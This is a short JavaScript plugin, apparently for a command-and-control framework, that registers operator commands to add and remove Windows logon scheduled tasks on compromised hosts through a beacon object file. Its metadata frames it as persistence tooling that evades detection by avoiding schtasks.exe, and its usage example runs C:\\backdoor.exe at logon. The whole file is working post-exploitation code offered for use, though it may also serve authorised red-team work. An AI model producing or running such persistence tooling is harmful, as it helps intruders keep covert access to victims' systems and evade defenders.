var metadata = {
    name: "PersisTask",
    description: "Scheduled task persistence via COM objects (OPSEC - no schtasks.exe)"
};

var cmd_persistask_add = ax.create_command("persistask-add",
    "Create a logon scheduled task for persistence using COM objects",
    "persistask-add --name MyTask --cmd C:\\\\backdoor.exe");
cmd_persistask_add.addArgFlagString("--name", "taskname", true, "Scheduled task name");
cmd_persistask_add.addArgFlagString("--cmd", "command", true, "Command to execute at logon");
cmd_persistask_add.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let taskName = String(parsed_json["taskname"] || parsed_json["--name"] || "");
    let cmd = String(parsed_json["command"] || parsed_json["--cmd"] || "");

    let bof_params = ax.bof_pack("cstr,cstr,cstr", ["add", taskName, cmd]);
    let bof_path = ax.script_dir() + "persistask." + ax.arch(id) + ".o";

    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`,
        "Task: add scheduled task '" + taskName + "' for persistence");
});

var cmd_persistask_remove = ax.create_command("persistask-remove",
    "Remove a scheduled task",
    "persistask-remove --name MyTask");
cmd_persistask_remove.addArgFlagString("--name", "taskname", true, "Scheduled task name to remove");
cmd_persistask_remove.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let taskName = String(parsed_json["taskname"] || parsed_json["--name"] || "");

    let bof_params = ax.bof_pack("cstr,cstr,cstr", ["remove", taskName, ""]);
    let bof_path = ax.script_dir() + "persistask." + ax.arch(id) + ".o";

    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`,
        "Task: remove scheduled task '" + taskName + "'");
});

var group_persistask = ax.create_commands_group("PersisTask",
    [cmd_persistask_add, cmd_persistask_remove]);
ax.register_commands_group(group_persistask, ["beacon", "kharon", "gopher"], ["windows"], []);
